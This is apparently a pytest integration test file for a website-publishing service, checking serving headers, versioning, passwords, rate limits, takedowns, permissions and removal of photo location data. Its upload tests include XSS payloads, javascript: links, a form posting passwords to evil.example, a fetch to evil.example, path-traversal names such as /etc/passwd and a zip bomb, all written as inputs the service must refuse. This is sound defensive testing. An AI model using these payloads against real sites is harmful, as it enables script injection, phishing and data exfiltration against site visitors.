"""Publishing: what is served, to whom, and above all what is refused (ADR-0029)."""

import hashlib
import io
import json
import zipfile
from datetime import UTC, datetime, timedelta
from types import SimpleNamespace

import httpx
import pytest
from PIL import Image
from sqlalchemy import text

from app import publish_admin, publishing
from app.core.config import Settings
from app.db.session import session_scope
from app.services import blob_gc, publication_service, published_service, site_files
from tests.integration.biz import file_part, join, make_org, make_project, make_workspace, ok, png
from tests.integration.conftest import PASSWORD

SITE = "http://sites.test"


@pytest.fixture
def db_settings(db_settings) -> Settings:
    return db_settings.model_copy(update={"publish_url": SITE, "publish_versions_kept": 3})


@pytest.fixture
def publish_settings(db_settings, role_urls) -> Settings:
    """Of the publishing server, which has a role of its own in the database."""
    return db_settings.model_copy(update={"database_url": role_urls["publish"]})


@pytest.fixture(autouse=True)
def reachable(monkeypatch):
    async def yes(_):
        return True

    monkeypatch.setattr(publication_service, "_reachable", yes)


@pytest.fixture
async def public(app, publish_settings):
    """A visitor: no account, at the publishing origin."""
    served = publishing.create_app(publish_settings)
    transport = httpx.ASGITransport(app=served)
    async with httpx.AsyncClient(transport=transport, base_url=SITE) as client:
        yield client
    await served.state.engine.dispose()
    await served.state.rate_engine.dispose()


def page(body: str = "<h1>Hello</h1>", head: str = "") -> str:
    return (
        '<!doctype html>\n<html lang="en"><head><meta charset="utf-8"><title>T</title>'
        f'<link rel="stylesheet" href="styles.css">{head}</head>'
        f'<body class="n">{body}</body></html>'
    )


def site(files: dict | None = None) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as zf:
        for name, data in {"index.html": page(), "styles.css": "body{}", **(files or {})}.items():
            zf.writestr(name, data)
    return out.getvalue()


async def send(actor, project: str, archive: bytes | None = None, status: int = 201, **fields):
    r = await actor.post(
        f"/projects/{project}/publication",
        files=file_part(archive or site(), "site.zip"),
        data=fields,
    )
    return ok(r, status)


@pytest.fixture
async def owner(people):
    return await people.make("pub")


async def personal(actor) -> str:
    return ok(await actor.post("/projects", json={"name": "Mine", "kind": "website"}), 201)["id"]


# --- publishing and serving --------------------------------------------------------------------


async def test_publish_serve_republish_restore_unpublish(owner, public):
    project = await personal(owner)
    assert ok(await owner.get(f"/projects/{project}/publication")) == {
        "configured": True,
        "site": None,
    }
    first = (await send(owner, project, name="my-site"))["site"]
    assert first["address"] == f"{SITE}/my-site/"
    assert (first["state"], first["published_by"]) == ("up", "pub")

    r = await public.get("/my-site/")
    assert r.status_code == 200 and "<h1>Hello</h1>" in r.text
    assert r.headers["content-security-policy"] == publishing.SITE_CSP
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["x-robots-tag"] == "noindex, nofollow"
    assert r.headers["cache-control"] == "public, no-cache"
    assert "set-cookie" not in r.headers
    again = await public.get("/my-site/", headers={"If-None-Match": r.headers["etag"]})
    assert again.status_code == 304
    assert (await public.get("/my-site/styles.css")).headers["content-type"].startswith("text/css")
    assert (await public.get("/my-site")).headers["location"] == "/my-site/"

    # Search engines are let in only when the publisher says so.
    ok(await owner.patch(f"/projects/{project}/publication", json={"indexable": True}))
    assert "x-robots-tag" not in (await public.get("/my-site/")).headers

    second = await send(owner, project, site({"index.html": page("<h1>Second</h1>")}))
    assert [(v["number"], v["live"]) for v in second["site"]["versions"]] == [(2, True), (1, False)]
    assert "Second" in (await public.get("/my-site/")).text

    ok(await owner.post(f"/projects/{project}/publication/versions/1/restore"))
    assert "Hello" in (await public.get("/my-site/")).text
    ok(await owner.post(f"/projects/{project}/publication/versions/9/restore"), 404)

    off = ok(await owner.delete(f"/projects/{project}/publication"))["site"]
    assert (off["state"], off["unpublished_by"]) == ("off", "pub")
    gone = await public.get("/my-site/", headers={"If-None-Match": r.headers["etag"]})
    assert gone.status_code == 404 and gone.headers["clear-site-data"] == '"cache"'
    assert (await public.get("/my-site/styles.css")).status_code == 404

    # Only the newest few are kept, and the address stays the project's.
    for i in range(3):
        last = await send(owner, project, site({"index.html": page(f"<p>{i}</p>")}))
    assert [v["number"] for v in last["site"]["versions"]] == [5, 4, 3]
    assert last["site"]["name"] == "my-site"


async def test_names(owner, public, people):
    a, b = await personal(owner), await personal(owner)
    for bad in ("Ab", "a_b-c", "-abc", "a--b", "x" * 41, "a/b", ".."):
        r = await send(owner, a, status=422, name=bad)
        assert r["error"]["code"] == "invalid_name", bad
    assert (await send(owner, a, status=422, name="api"))["error"]["code"] == "reserved_name"
    await send(owner, a, name="taken")
    assert (await send(owner, b, status=409, name="taken"))["error"]["code"] == "name_taken"
    other = await people.make("other")
    r = await send(other, await personal(other), status=409, name="taken")
    assert r["error"]["code"] == "name_taken"
    # None chosen: one nobody can guess.
    made = (await send(owner, b))["site"]["name"]
    assert made.startswith("p-") and len(made) == 18
    # A renamed site leaves its old address at once.
    ok(await owner.patch(f"/projects/{a}/publication", json={"name": "moved"}))
    assert (await public.get("/taken/")).status_code == 404
    assert (await public.get("/moved/")).status_code == 200


async def test_the_two_origins_refuse_each_other(owner, public, client):
    await send(owner, await personal(owner), name="origins")
    r = await client.get("/capabilities", headers={"Host": "sites.test"})
    assert r.status_code == 404
    assert ok(await client.get("/capabilities"))["publishing"] is True
    for host in ("test", "localhost:8000", "evil.example"):
        refused = await public.get("/origins/", headers={"Host": host})
        assert refused.status_code == 404, host
    assert (await public.get("/_health", headers={"Host": "anything"})).status_code == 200
    # The API's routes and cookies mean nothing here.
    for path in ("/auth/me", "/capabilities", "/docs", "/openapi.json", "/files/x"):
        assert (await public.get(path)).status_code == 404, path


@pytest.mark.parametrize(
    "url",
    ["http://localhost:9000", "http://localhost:5173", "https://sites.test/path", "ftp://s.t"],
)
def test_a_publishing_address_needs_a_host_of_its_own(settings, url):
    values = settings.model_dump() | {"publish_url": url}
    with pytest.raises(ValueError, match="PUBLISH_URL"):
        Settings(_env_file=None, **values)


async def test_not_set_up(owner, app, client):
    app.state.settings.publish_url = None
    assert ok(await client.get("/capabilities"))["publishing"] is False
    project = await personal(owner)
    r = await send(owner, project, status=409)
    assert r["error"]["code"] == "publishing_not_configured"
    assert ok(await owner.get(f"/projects/{project}/publication")) == {
        "configured": False,
        "site": None,
    }


# --- what is uploaded is not trusted -----------------------------------------------------------


@pytest.mark.parametrize(
    "body",
    [
        "<script>alert(1)</script>",
        '<script src="https://evil.example/x.js"></script>',
        '<script src="motion.js">alert(1)</script>',
        '<img src="x.png" onerror="alert(1)">',
        '<div OnClick="alert(1)">x</div>',
        '<a href="javascript:alert(1)">x</a>',
        '<a href=" JaVa\tScRiPt:alert(1)">x</a>',
        '<a href="data:text/html,<script>alert(1)</script>">x</a>',
        '<iframe src="https://evil.example"></iframe>',
        '<form action="https://evil.example"><input name="password"></form>',
        '<base href="https://evil.example/">',
        '<object data="x"></object>',
        "<style>@import url(https://evil.example/x.css)</style>",
        '<img src="https://tracker.example/pixel.gif">',
        '<img src="//tracker.example/pixel.gif">',
        '<img src="../other/pixel.gif">',
        '<div style="background:url(https://tracker.example/p)">x</div>',
        '<svg><a xlink:href="javascript:alert(1)">x</a></svg>',
        '<svg><animate attributeName="href" to="javascript:alert(1)"></animate></svg>',
        "<svg><foreignobject><p>x</p></foreignobject></svg>",
        """<div data-ix='[{"actions":[{"do":"go","href":"javascript:alert(1)"}]}]'>x</div>""",
        "<div data-ix='not json'>x</div>",
        """<div data-hover='[{"actions":[{"do":"go","href":"javascript:alert(1)"}]}]'>x</div>""",
        """<p data-delay='{"after":1,"rules":"""
        """[{"actions":[{"do":"go","href":"javascript:a()"}]}]}'>""",
        "<div data-delay='[]'>x</div>",
    ],
)
async def test_hostile_markup_is_refused(owner, public, body):
    project = await personal(owner)
    r = await send(owner, project, site({"index.html": page(body)}), status=422, name="hostile")
    assert r["error"]["code"] == "unsafe_site", r
    assert (await public.get("/hostile/")).status_code == 404


async def test_meta_refresh_is_refused(owner):
    project = await personal(owner)
    head = '<meta http-equiv="refresh" content="0;url=https://evil.example">'
    await send(owner, project, site({"index.html": page(head=head)}), status=422)


async def test_text_stays_text_and_other_hosts_are_dropped(owner, public):
    written = "&lt;script&gt;alert(1)&lt;/script&gt; &quot; onload=x"
    head = (
        '<link rel="preconnect" href="https://fonts.gstatic.com">'
        '<link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=Inter">'
    )
    body = f"<p>{written}</p><!-- <script>x</script> --><p title='\"><script>'>q</p>"
    project = await personal(owner)
    await send(owner, project, site({"index.html": page(body, head)}), name="text-only")
    served = (await public.get("/text-only/")).text
    assert "<script" not in served and "googleapis" not in served
    assert "&lt;script&gt;alert(1)&lt;/script&gt;" in served
    assert 'title="&quot;&gt;&lt;script&gt;"' in served


async def test_uploaded_scripts_are_never_served(owner, public):
    data = {"key": "rune-x", "vars": {"a": "</script>\nstartInteractions(document,"}, "modes": {}}
    forged = f"fetch('//evil.example')\nstartInteractions(document,{json.dumps(data)});\n}})();\n"
    project = await personal(owner)
    body = (
        '<h1>x</h1><script src="motion.js"></script><script src="interactions.js" defer></script>'
    )
    await send(
        owner,
        project,
        site({"index.html": page(body), "motion.js": "evil()", "interactions.js": forged}),
        name="scripted",
    )
    assert (await public.get("/scripted/motion.js")).text == site_files.MOTION
    served = (await public.get("/scripted/interactions.js")).text
    assert "evil.example" not in served
    assert served.startswith(site_files.INTERACTIONS_START)
    assert served.endswith(site_files.INTERACTIONS_END)

    for forged in (
        "alert(1)",
        f"{site_files.INTERACTIONS_START}alert(1){site_files.INTERACTIONS_END}",
    ):
        await send(owner, project, site({"interactions.js": forged}), status=422)


@pytest.mark.parametrize(
    "name",
    [
        "../index.html",
        "a/../../x.png",
        "/etc/passwd",
        "assets\\..\\x.png",
        "x.svg",
        "x.php",
        "assets/x.html",
        "other.js",
        ".htaccess",
        "INDEX.HTML",
    ],
)
async def test_only_the_files_of_a_website(owner, name):
    project = await personal(owner)
    await send(owner, project, site({name: "x"}), status=422)


async def test_archive_limits(owner, app):
    project = await personal(owner)
    lying = site({"assets/a-1.png": b"not a picture"})
    assert (await send(owner, project, lying, status=422))["error"]["code"] == "unsafe_site"
    assert (await send(owner, project, b"PK nonsense", status=422))["error"]["code"] == (
        "invalid_archive"
    )
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as zf:
        zf.writestr("about.html", page())
    assert (await send(owner, project, out.getvalue(), status=422))["error"]["code"] == (
        "no_home_page"
    )
    app.state.settings.publish_max_bytes = 10_000
    bomb = io.BytesIO()
    with zipfile.ZipFile(bomb, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("index.html", page("<p>" + "a" * 1_000_000 + "</p>"))
    assert len(bomb.getvalue()) < 5000
    await send(owner, project, bomb.getvalue(), status=413)
    app.state.settings.publish_max_files = 3
    await send(owner, project, site({"a.html": page(), "b.html": page()}), status=413)


async def test_pictures_are_served_and_unknown_kinds_left_out(owner, public):
    project = await personal(owner)
    files = {"assets/dot-0a1b.png": png(), "assets/drawing-ff.bin": "<svg/>"}
    await send(owner, project, site(files), name="pictures")
    r = await public.get("/pictures/assets/dot-0a1b.png")
    assert r.content == png() and r.headers["content-type"] == "image/png"
    assert (await public.get("/pictures/assets/drawing-ff.bin")).status_code == 404
    for path in ("..%2F..%2Fsecret", "%2e%2e/styles.css", "assets/", "nothing.html"):
        assert (await public.get(f"/pictures/{path}")).status_code == 404, path


def box(kind: bytes, *inside: bytes) -> bytes:
    data = b"".join(inside)
    return (len(data) + 8).to_bytes(4, "big") + kind + data


PLACE = b"\x00\x12\x15\xc7+48.8584+002.2945/"
FILM = (
    box(b"ftyp", b"isom\x00\x00\x02\x00isomavc1")
    + box(b"moov", box(b"mvhd", b"\x00" * 100), box(b"udta", box(b"\xa9xyz", PLACE)))
    + box(b"mdat", bytes(range(256)))
)


async def test_a_film_is_served_in_parts_without_its_place(owner, public):
    project = await personal(owner)
    source = '<source src="assets/tour-0a1b.mp4" type="video/mp4">'
    body = f'<video poster="assets/dot-0a1b.png" muted loop>{source}</video>'
    files = {"index.html": page(body), "assets/tour-0a1b.mp4": FILM, "assets/dot-0a1b.png": png()}
    await send(owner, project, site(files), name="films")
    home = await public.get("/films/")
    assert source in home.text and "</source>" not in home.text
    assert "media-src 'self'" in home.headers["content-security-policy"]
    whole = await public.get("/films/assets/tour-0a1b.mp4")
    assert whole.headers["content-type"] == "video/mp4"
    assert whole.headers["accept-ranges"] == "bytes"
    # Where it was filmed is gone, and nothing else has moved.
    assert b"48.8584" not in whole.content and len(whole.content) == len(FILM)
    assert whole.content[-256:] == FILM[-256:]
    # Safari plays nothing from a server that cannot do this.
    part = await public.get("/films/assets/tour-0a1b.mp4", headers={"Range": "bytes=4-7"})
    assert part.status_code == 206 and part.content == b"ftyp"
    assert part.headers["content-range"] == f"bytes 4-7/{len(FILM)}"
    beyond = await public.get("/films/assets/tour-0a1b.mp4", headers={"Range": "bytes=99999-"})
    assert beyond.status_code == 416
    seen = {"If-None-Match": whole.headers["etag"]}
    assert (await public.get("/films/assets/tour-0a1b.mp4", headers=seen)).status_code == 304


async def test_a_film_must_be_one_and_come_from_the_site(owner):
    project = await personal(owner)
    await send(owner, project, site({"assets/x-1.mp4": b"<html>"}), status=422)
    for src in ("https://example.com/a.mp4", "/other/assets/a.mp4", "../other/a.mp4"):
        for body in (f'<video src="{src}"></video>', f'<video><source src="{src}"></video>'):
            await send(owner, project, site({"index.html": page(body)}), status=422)


# --- password -----------------------------------------------------------------------------------


async def test_password(owner, public, app):
    project = await personal(owner)
    r = await send(owner, project, status=422, password="short")
    assert r["error"]["code"] == "weak_password"
    made = await send(owner, project, name="locked", password="open sesame")
    assert made["site"]["password"] is True

    for path in ("/locked/", "/locked/styles.css"):
        closed = await public.get(path)
        assert closed.status_code == 401 and "Hello" not in closed.text
        assert closed.headers["content-security-policy"] == publishing.FORM_CSP
    wrong = await public.post("/locked/_unlock", data={"password": "nope nope"})
    assert wrong.status_code == 401 and "set-cookie" not in wrong.headers

    right = await public.post("/locked/_unlock", data={"password": "open sesame"})
    assert right.status_code == 303
    cookie = right.headers["set-cookie"].lower()
    assert "path=/locked/" in cookie and "httponly" in cookie and "domain=" not in cookie
    opened = await public.get("/locked/")
    assert "Hello" in opened.text and opened.headers["cache-control"] == "private, no-store"

    # One site's cookie opens no other.
    second = await personal(owner)
    await send(owner, second, name="locked-too", password="open sesame")
    value = right.cookies["rune_site"]
    public.cookies.clear()
    other = await public.get("/locked-too/", headers={"Cookie": f"rune_site={value}"})
    assert other.status_code == 401

    # A new password ends the access given under the old one; a republish keeps the password.
    headers = {"Cookie": f"rune_site={value}"}
    await send(owner, project)
    assert (await public.get("/locked/", headers=headers)).status_code == 200
    ok(await owner.patch(f"/projects/{project}/publication", json={"password": "another one"}))
    assert (await public.get("/locked/", headers=headers)).status_code == 401
    cleared = ok(await owner.patch(f"/projects/{project}/publication", json={"password": ""}))
    assert cleared["site"]["password"] is False
    assert (await public.get("/locked/")).status_code == 200


async def test_password_attempts_are_limited(owner, public):
    project = await personal(owner)
    await send(owner, project, name="guessed", password="open sesame")
    huge = await public.post("/guessed/_unlock", data={"password": "a" * 100_000})
    assert huge.status_code == 413
    codes = [
        (await public.post("/guessed/_unlock", data={"password": f"guess {i}"})).status_code
        for i in range(7)
    ]
    # Five tries a minute, the oversized one among them.
    assert codes == [401] * 4 + [429] * 3
    r = await public.post("/guessed/_unlock", data={"password": "open sesame"})
    assert r.status_code == 429 and "retry-after" in r.headers


# --- reports and taking down --------------------------------------------------------------------


async def test_report_and_take_down(owner, public, app):
    project = await personal(owner)
    await send(owner, project, name="bad-page")
    assert 'value="bad-page"' in (await public.get("/_report?site=bad-page")).text
    assert '"><' not in (await public.get('/_report?site="><script>')).text.split("value=")[1][:40]
    r = await public.post(
        "/_report", data={"site": f"{SITE}/bad-page/", "reason": "Pretends to be a bank"}
    )
    assert r.status_code == 200 and "Report sent" in r.text
    assert (
        await public.post("/_report", data={"site": "nothing", "reason": "x"})
    ).status_code == 404
    assert ok(await owner.get(f"/projects/{project}/publication"))["site"]["reports"] == 1

    async for session in session_scope(app.state.session_factory):
        assert "Pretends to be a bank" in (await publish_admin.reports(session))[0]
        assert await publish_admin.set_blocked(session, "bad-page", True)
    assert (await public.get("/bad-page/")).status_code == 404
    assert ok(await owner.get(f"/projects/{project}/publication"))["site"]["state"] == "blocked"
    for attempt in (
        await send(owner, project, status=409, name="elsewhere"),
        ok(await owner.post(f"/projects/{project}/publication/versions/1/restore"), 409),
    ):
        assert attempt["error"]["code"] == "publication_blocked"
    ok(await owner.delete(f"/projects/{project}/publication"))

    async for session in session_scope(app.state.session_factory):
        assert await publish_admin.set_blocked(session, "bad-page", False)
    assert (await public.get("/bad-page/")).status_code == 404  # still unpublished by its owner


async def test_reports_are_limited(owner, public):
    await send(owner, await personal(owner), name="noisy")
    codes = [
        (await public.post("/_report", data={"site": "noisy", "reason": "x"})).status_code
        for _ in range(4)
    ]
    assert codes == [200, 200, 200, 429]


# --- who may publish ----------------------------------------------------------------------------


async def test_only_those_allowed_may_publish(people, public, app):
    boss = await people.make("boss")
    org = await make_org(boss)
    ws = await make_workspace(boss, org, "Web")
    project = (await make_project(boss, org, ws))["id"]
    creator = await join(boss, org, await people.make("maker"), "creator", [ws], "edit")
    viewer = await join(boss, org, await people.make("looker"), "viewer", [ws])
    guest = await join(boss, org, await people.make("guest"), "guest", [ws], "edit")
    stranger = await people.make("stranger")
    address = f"/projects/{project}/publication"

    assert (await send(creator, project, name="team-site"))["site"]["published_by"] == "maker"
    assert ok(await viewer.get(address))["site"]["name"] == "team-site"
    for actor in (viewer, guest):
        await send(actor, project, status=403)
        ok(await actor.delete(address), 403)
        ok(await actor.patch(address, json={"password": "open sesame"}), 403)
        ok(await actor.post(f"{address}/versions/1/restore"), 403)
        ok(await actor.delete(f"{address}/versions/1"), 403)
    for call in (
        stranger.get(address),
        stranger.delete(address),
        stranger.post(f"{address}/versions/1/restore"),
        stranger.delete(f"{address}/versions/1"),
    ):
        ok(await call, 404)
    await send(stranger, project, status=404)
    async with people.client() as nobody:
        assert (await nobody.get(address)).status_code == 401
        # A cookie without the header that shows the request came from the app.
        assert (await boss.client.delete(address)).status_code == 403
    assert (await public.get("/team-site/")).status_code == 200

    async with app.state.engine.begin() as conn:
        await conn.execute(text("SET LOCAL ROLE rune_app"))
        for table in ("publications", "publication_versions", "published_files"):
            assert await conn.scalar(text(f"SELECT count(*) FROM {table}")) == 0  # noqa: S608

    # Deleting the organisation takes its sites with it.
    ok(await boss.delete(f"/orgs/{org}"), 204)
    assert (await public.get("/team-site/")).status_code == 404


async def test_a_deleted_project_leaves_the_web(owner, public):
    project = await personal(owner)
    await send(owner, project, name="short-lived")
    ok(await owner.delete(f"/projects/{project}"), 204)
    assert (await public.get("/short-lived/")).status_code == 404


async def test_a_moved_project_keeps_its_address_and_goes_off(people, public):
    boss = await people.make("mover")
    project = await personal(boss)
    await send(boss, project, site({"assets/dot-1.png": png()}), name="moving")
    org = await make_org(boss)
    ws = await make_workspace(boss, org, "Web")
    ok(await boss.post(f"/projects/{project}/move", json={"workspace_id": ws}))
    assert (await public.get("/moving/")).status_code == 404
    status = ok(await boss.get(f"/projects/{project}/publication"))["site"]
    assert (status["name"], status["state"], status["versions"]) == ("moving", "off", [])
    await send(boss, project)
    assert (await public.get("/moving/")).status_code == 200


async def test_deleting_the_account_removes_the_site(owner, public):
    await send(owner, await personal(owner), site({"assets/dot-1.png": png()}), name="leaving")
    ok(await owner.post("/account/delete", json={"password": PASSWORD}), 204)
    assert (await public.get("/leaving/")).status_code == 404


async def test_published_files_are_not_collected(owner, public, app):
    project = await personal(owner)
    await send(owner, project, site({"assets/dot-1.png": png()}), name="kept")
    later = datetime.now(UTC) + timedelta(days=30)
    await blob_gc.collect(
        app.state.storage, app.state.session_factory, timedelta(hours=24), now=later
    )
    assert (await public.get("/kept/assets/dot-1.png")).status_code == 200


async def test_an_earlier_version_is_deleted_with_its_files(people, public, app):
    boss = await people.make("cleaner")
    org = await make_org(boss)
    ws = await make_workspace(boss, org, "Web")
    project = (await make_project(boss, org, ws))["id"]
    creator = await join(boss, org, await people.make("maker"), "creator", [ws], "edit")
    other = await people.make("neighbour")
    theirs = await personal(other)
    await send(other, theirs)
    address = f"/projects/{project}/publication"
    alone, shared = png((1, 2, 3)), png((4, 5, 6))
    pictures = {"assets/alone-1.png": alone, "assets/shared-1.png": shared}
    await send(creator, project, site(pictures), name="tidy")
    await send(creator, project, site({"assets/shared-1.png": shared}))

    async def kept(data: bytes) -> bool:
        await blob_gc.collect(
            app.state.storage,
            app.state.session_factory,
            timedelta(hours=24),
            now=datetime.now(UTC) + timedelta(days=30),
        )
        async with app.state.engine.connect() as conn:
            found = text("SELECT count(*) FROM blobs WHERE sha256 = :s AND org_id = :o")
            sha = hashlib.sha256(data).hexdigest()
            return await conn.scalar(found, {"s": sha, "o": org}) == 1

    assert await kept(alone) and await kept(shared)
    refused = ok(await boss.delete(f"{address}/versions/2"), 409)
    assert refused["error"]["code"] == "version_on_show"
    ok(await boss.delete(f"{address}/versions/7"), 404)
    # The number of another site's version opens nothing.
    ok(await other.delete(f"{address}/versions/1"), 404)
    left = ok(await creator.delete(f"{address}/versions/1"))["site"]
    assert [v["number"] for v in left["versions"]] == [2]
    assert not await kept(alone) and await kept(shared)
    assert (await public.get("/tidy/assets/shared-1.png")).content == shared
    ok(await boss.post(f"{address}/versions/1/restore"), 404)

    log = ok(await boss.get(f"/orgs/{org}/security-log?kind=project.version_deleted"))["items"]
    assert [(e["object_id"], e["meta"]["number"]) for e in log] == [(project, 1)]

    # A number is never given out twice, also when the newest version was deleted.
    ok(await boss.delete(address))
    assert ok(await boss.delete(f"{address}/versions/2"))["site"]["versions"] == []
    assert (await send(boss, project))["site"]["versions"][0]["number"] == 3


async def test_versions_from_before_the_repair_say_so(owner):
    project = await personal(owner)
    with_picture = site({"assets/dot-1.png": png()})
    await send(owner, project, with_picture)
    await send(owner, project)  # nothing in it to worry about
    made = await send(owner, project, with_picture, exporter="1")
    assert [v["before_repair"] for v in made["site"]["versions"]] == [False, False, True]


async def test_nobody_learns_where_a_photo_was_taken(owner, public):
    project = await personal(owner)
    notes = Image.Exif()
    notes[0x0112], notes[0x010F] = 6, "Pat's camera"
    notes.get_ifd(0x8825).update({1: "N", 2: (52.0, 31.0, 12.34)})
    out = io.BytesIO()
    Image.effect_noise((32, 20), 50).convert("RGB").save(out, "JPEG", exif=notes.tobytes())
    photo = out.getvalue()
    body = '<img src="assets/photo-1.jpg" alt="">'
    archive = site({"assets/photo-1.jpg": photo, "index.html": page(body)})
    await send(owner, project, archive, name="photo")
    assert "assets/photo-1.jpg" in (await public.get("/photo/")).text
    r = await public.get("/photo/assets/photo-1.jpg")
    shown = Image.open(io.BytesIO(r.content))
    assert r.headers["content-type"] == "image/jpeg" and b"Pat's camera" not in r.content
    assert shown.getexif().get(0x0112) == 6 and not shown.getexif().get_ifd(0x8825)
    assert shown.tobytes() == Image.open(io.BytesIO(photo)).tobytes()

    broken = png()[:20]  # nothing left that could be drawn anew
    refused = await send(owner, project, site({"assets/dot-1.png": broken}), status=422)
    assert refused["error"]["code"] == "unsafe_site" and "damaged" in refused["error"]["message"]


async def test_status_says_when_the_server_does_not_answer(owner, monkeypatch, db_settings):
    monkeypatch.undo()
    project = await personal(owner)
    made = await send(owner, project)
    assert made["site"]["state"] == "unreachable"


# --- odd input -----------------------------------------------------------------------------------


async def test_the_picture_of_a_shared_link_has_its_whole_address(owner, public):
    project = await personal(owner)
    head = (
        '<meta property="og:title" content="T">'
        '<meta property="og:image" content="assets/dot-0a1b.png">'
    )
    files = {"index.html": page(head=head), "about.html": page(), "assets/dot-0a1b.png": png()}
    await send(owner, project, site(files), name="shared")
    first = await public.get("/shared/")
    assert f'property="og:image" content="{SITE}/shared/assets/dot-0a1b.png"' in first.text
    assert 'property="og:title" content="T"' in first.text
    known = {"If-None-Match": first.headers["etag"]}
    assert (await public.get("/shared/", headers=known)).status_code == 304

    # Under another name the page is another one, also for a browser that kept it.
    ok(await owner.patch(f"/projects/{project}/publication", json={"name": "moved-on"}))
    second = await public.get("/moved-on/", headers=known)
    assert second.status_code == 200
    assert f"{SITE}/moved-on/assets/dot-0a1b.png" in second.text


async def test_a_site_in_several_languages(owner, public):
    project = await personal(owner)
    links = (
        '<link rel="alternate" hreflang="de" href="de.html">'
        '<link rel="alternate" hreflang="x&quot;y" href="de.html">'
        '<link rel="alternate" hreflang="fr" href="https://evil.example/fr.html">'
        '<link rel="stylesheet" href="styles-de.css">'
        '<link rel="stylesheet" href="https://evil.example/styles.css">'
    )
    german = page('<h1>Brot</h1><a href="index.html">English</a>', links).replace(
        '<html lang="en">', '<html lang="ar" dir="rtl">'
    )
    files = {"de.html": german, "styles-de.css": "h1{color:red}"}
    await send(owner, project, site(files), name="tongues")
    served = (await public.get("/tongues/de.html")).text
    assert '<html lang="ar" dir="rtl">' in served
    assert f'hreflang="de" href="{SITE}/tongues/de.html"' in served
    assert served.count("hreflang") == 1
    assert 'href="styles-de.css"' in served
    assert "evil.example" not in served
    r = await public.get("/tongues/styles-de.css")
    assert r.status_code == 200 and r.headers["content-type"].startswith("text/css")

    bad = {"styles-de.css": "a{background:url(//evil.example/x)}"}
    await send(owner, project, site(bad), status=422)
    await send(owner, project, site({"styles-de.css\n": "a{}"}), status=422)


async def test_a_line_break_is_no_part_of_a_name(owner):
    project = await personal(owner)
    await send(owner, project, status=422, name="my-site\n")
    await send(owner, project, site({"assets/a.png\n": png()}), status=422)
    await send(owner, project, site({"about.html\n": page()}), status=422)
    await send(owner, project, name="my-site")
    r = await owner.patch(f"/projects/{project}/publication", json={"name": "other\n"})
    assert r.status_code == 422


@pytest.mark.parametrize("url", ["../other/assets/a.png", "%2e%2E/other/assets/a.png"])
async def test_a_site_loads_nothing_of_another(owner, url):
    project = await personal(owner)
    await send(owner, project, site({"index.html": page(f'<img src="{url}">')}), status=422)
    await send(owner, project, site({"styles.css": f"a{{background:url({url})}}"}), status=422)


@pytest.mark.parametrize("cookie", ["\u00b2.x", "9" * 5000 + ".x", ".", "x"])
def test_a_broken_access_cookie_opens_nothing(db_settings, cookie):
    locked = SimpleNamespace(id="s", password_hash="h", password_version=1)
    assert published_service.has_access(db_settings, locked, cookie) is False
